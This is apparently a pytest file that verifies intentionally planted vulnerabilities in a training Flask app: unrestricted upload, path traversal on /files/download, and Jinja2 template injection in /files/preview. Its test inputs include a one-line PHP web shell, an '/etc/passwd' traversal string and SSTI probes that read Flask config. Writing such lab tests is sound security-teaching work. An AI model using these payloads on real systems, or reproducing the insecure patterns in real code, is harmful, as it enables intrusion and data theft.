"""Tests for /files/* routes.

Covers:
  V09 — Unrestricted file upload  (no extension/MIME check, no secure_filename)
  V10 — Path traversal on /files/download  (?name=../../etc/passwd)
  V19 — SSTI via /files/preview/<filename>  (render_template_string on uploaded content)
  Chain D step coverage  (upload malicious template → preview triggers Jinja2 execution)
"""
import io
import os

import pytest


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _upload(client, filename, content, content_type="text/plain"):
    return client.post(
        "/files/upload",
        data={"file": (io.BytesIO(content.encode()), filename)},
        content_type="multipart/form-data",
        follow_redirects=True,
    )


# ---------------------------------------------------------------------------
# Baseline file management
# ---------------------------------------------------------------------------

class TestFilesBaseline:
    def test_index_requires_login(self, client):
        r = client.get("/files/", follow_redirects=False)
        assert r.status_code == 302

    def test_index_renders_for_authenticated_user(self, client, user_client):
        r = user_client.get("/files/")
        assert r.status_code == 200

    def test_upload_requires_login(self, client):
        r = _upload(client, "test.txt", "content")
        assert b"Employee Login" in r.data or r.status_code == 302

    def test_upload_plain_text_file_succeeds(self, client, user_client, app_env):
        r = _upload(user_client, "hello.txt", "hello world")
        assert r.status_code == 200
        assert os.path.isfile(os.path.join(app_env["uploads"], "hello.txt"))

    def test_uploaded_file_content_matches(self, client, user_client, app_env):
        _upload(user_client, "content_check.txt", "EXACT_CONTENT_MARKER")
        path = os.path.join(app_env["uploads"], "content_check.txt")
        with open(path) as fh:
            assert fh.read() == "EXACT_CONTENT_MARKER"


# ---------------------------------------------------------------------------
# V09 — Unrestricted file upload
# ---------------------------------------------------------------------------

class TestV09UnrestrictedUpload:
    """V09: no extension check, no MIME type check, no secure_filename().
    Attacker can upload any file type including server-side executable templates."""

    def test_html_file_accepted(self, client, user_client, app_env):
        r = _upload(user_client, "evil.html", "<b>html body</b>")
        assert r.status_code == 200
        assert os.path.isfile(os.path.join(app_env["uploads"], "evil.html"))

    def test_jinja2_template_file_accepted(self, client, user_client, app_env):
        r = _upload(user_client, "payload.jinja2", "{{7*7}}")
        assert r.status_code == 200
        assert os.path.isfile(os.path.join(app_env["uploads"], "payload.jinja2"))

    def test_php_file_accepted(self, client, user_client, app_env):
        r = _upload(user_client, "shell.php", "<?php system($_GET['cmd']); ?>")
        assert r.status_code == 200
        assert os.path.isfile(os.path.join(app_env["uploads"], "shell.php"))

    def test_shell_script_accepted(self, client, user_client, app_env):
        r = _upload(user_client, "exploit.sh", "#!/bin/bash\necho pwned")
        assert r.status_code == 200
        assert os.path.isfile(os.path.join(app_env["uploads"], "exploit.sh"))

    def test_filename_not_sanitised(self, client, user_client, app_env):
        """Original filename is used as-is — no secure_filename() normalisation."""
        r = _upload(user_client, "my file.txt", "spaces in name")
        assert r.status_code == 200
        assert os.path.isfile(os.path.join(app_env["uploads"], "my file.txt"))


# ---------------------------------------------------------------------------
# V10 — Path traversal on /files/download
# ---------------------------------------------------------------------------

class TestV10PathTraversal:
    """V10: the name parameter is joined to UPLOAD_DIR without sanitisation.
    Payloads like ?name=../secret.txt escape the upload directory."""

    def test_traversal_to_parent_dir_file(self, client, user_client, app_env):
        """Create a file one level above uploads/, read it via path traversal."""
        target = os.path.join(os.path.dirname(app_env["uploads"]), "traversal_target.txt")
        with open(target, "w") as fh:
            fh.write("TRAVERSAL_CONTENT_CONFIRMED")

        r = user_client.get("/files/download?name=../traversal_target.txt")
        # The path is resolved without sanitisation — either the file is served
        # or the error leaks the resolved path (confirming unsanitised join)
        assert r.status_code in (200, 404)
        if r.status_code == 200:
            assert b"TRAVERSAL_CONTENT_CONFIRMED" in r.data
        else:
            assert b"traversal_target.txt" in r.data or b"Resolved path" in r.data

    def test_traversal_error_leaks_resolved_path(self, client, user_client, app_env):
        """Error response includes the resolved path — confirms unsanitised os.path.join."""
        r = user_client.get("/files/download?name=../../../nonexistent_xyz")
        assert r.status_code == 404
        assert b"Resolved path" in r.data or b"nonexistent_xyz" in r.data

    def test_deep_traversal_not_blocked(self, client, user_client, app_env):
        """Deep traversal attempt is not rejected with 403 or 400."""
        r = user_client.get("/files/download?name=../../../../../../etc/passwd")
        assert r.status_code in (200, 404)
        assert r.status_code != 403

    def test_download_requires_login(self, client):
        r = client.get("/files/download?name=test.txt", follow_redirects=False)
        assert r.status_code == 302


# ---------------------------------------------------------------------------
# V19 — SSTI via template preview
# ---------------------------------------------------------------------------

class TestV19SSTIPreview:
    """V19: /files/preview/<filename> calls render_template_string() on the
    file contents, giving uploaded templates full Jinja2/Python access."""

    def test_arithmetic_expression_evaluated(self, client, user_client, app_env):
        """{{7*7}} in an uploaded file is evaluated to 49 by Jinja2."""
        _upload(user_client, "ssti_arith.html", "Result: {{7*7}}")
        r = client.get("/files/preview/ssti_arith.html")
        assert r.status_code == 200
        assert b"Result: 49" in r.data

    def test_string_filter_executed(self, client, user_client, app_env):
        """Jinja2 string filter executed inside template — confirms server-side rendering."""
        _upload(user_client, "ssti_filter.html", "{{'hello'|upper}}")
        r = client.get("/files/preview/ssti_filter.html")
        assert r.status_code == 200
        assert b"HELLO" in r.data

    def test_flask_config_accessible_from_template(self, client, user_client, app_env):
        """Flask's config object is reachable from within the uploaded template."""
        _upload(user_client, "ssti_config.html", "testing={{config.TESTING}}")
        r = client.get("/files/preview/ssti_config.html")
        assert r.status_code == 200
        assert b"True" in r.data

    def test_template_concatenation_evaluated(self, client, user_client, app_env):
        """Template string concatenation confirms full Jinja2 execution context."""
        _upload(user_client, "ssti_concat.html", "{{ 'pwn' ~ 'ed' }}")
        r = client.get("/files/preview/ssti_concat.html")
        assert r.status_code == 200
        assert b"pwned" in r.data

    def test_nonexistent_file_returns_404(self, client):
        r = client.get("/files/preview/does_not_exist_xyz.html")
        assert r.status_code == 404

    def test_preview_accessible_without_login(self, client, user_client, app_env):
        """Preview endpoint has no @login_required — unauthenticated users trigger SSTI."""
        _upload(user_client, "public_ssti.html", "{{2+2}}")
        r = client.get("/files/preview/public_ssti.html")
        assert r.status_code == 200
        assert b"4" in r.data
